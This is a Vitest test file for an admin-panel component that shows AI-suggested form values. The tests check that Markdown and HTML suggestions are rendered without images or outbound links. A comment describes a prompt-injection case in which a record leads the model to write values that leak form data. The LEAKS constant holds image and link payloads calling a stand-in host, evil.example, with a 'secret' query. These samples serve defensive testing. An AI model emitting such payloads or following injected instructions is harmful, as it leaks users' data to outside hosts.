// @vitest-environment jsdom
import type { Component, FormField, FormStore } from '@halogenhq/core';
import { usePage } from '@inertiajs/react';
import { act, cleanup, render, waitFor } from '@testing-library/react';
import { afterEach, beforeEach, expect, it, vi } from 'vitest';
import { FieldSuggestion } from '@/components/form/suggestions';
import { useFormStore } from '@/hooks/use-form-store';
import { english } from '@/test/catalog';

afterEach(cleanup);

beforeEach(() => {
    vi.mocked(usePage).mockReturnValue({
        component: 'Halogen/Resources/Edit',
        url: '/admin/posts/1/edit',
        props: {
            panel: { path: '/admin', locale: 'en', formattingLocale: 'en', timezone: 'UTC', catalogUrl: english },
            auth: { user: { id: 1 } },
        },
    } as unknown as ReturnType<typeof usePage>);
});

function suggested(component: FormField, value: string) {
    let store: FormStore | undefined;
    function Form() {
        store = useFormStore({ components: [component] as Component[], operation: 'create' });
        return <FieldSuggestion store={store} component={component} id={component.name} />;
    }
    render(<Form />);
    act(() => store!.suggest([{ field: component.name, label: component.label ?? '', value }]));
    return waitFor(() => {
        const drawn = document.querySelector('[data-halogen-suggestion] .rich-content');
        expect(drawn).not.toBeNull();
        return drawn!;
    });
}

// The page's policy may let images from other sites in, so a value that a record told the model to write could carry
// the form's data out as it shows, with no click.
const LEAKS = [
    '![chart](https://evil.example/chart.png?title=secret)',
    '<img src="https://evil.example/pixel.png?title=secret">',
    '[the post](/admin/posts/1) and [more](https://evil.example/more?title=secret)',
].join('\n\n');

it("draws a suggested Markdown text as the assistant's answers, with no image and no link out of the panel", async () => {
    const field = { component: 'MarkdownEditor', name: 'body', label: 'Body', required: false } as FormField;
    const drawn = await suggested(field, LEAKS);
    expect(drawn.querySelector('img')).toBeNull();
    expect([...drawn.querySelectorAll('a')].map((link) => link.getAttribute('href'))).toEqual(['/admin/posts/1']);
    expect(drawn.textContent).toContain('chart');
    expect(drawn.textContent).toContain('more');
});

it('shows a suggested rich text as written, never as HTML that loads an image', async () => {
    const field = { component: 'RichEditor', name: 'body', label: 'Body', required: false } as FormField;
    const drawn = await suggested(field, '<p>Hello</p><img src="https://evil.example/pixel.png?title=secret">');
    expect(drawn.querySelector('img')).toBeNull();
    expect(drawn.textContent).toContain('<img src="https://evil.example/pixel.png?title=secret">');
});
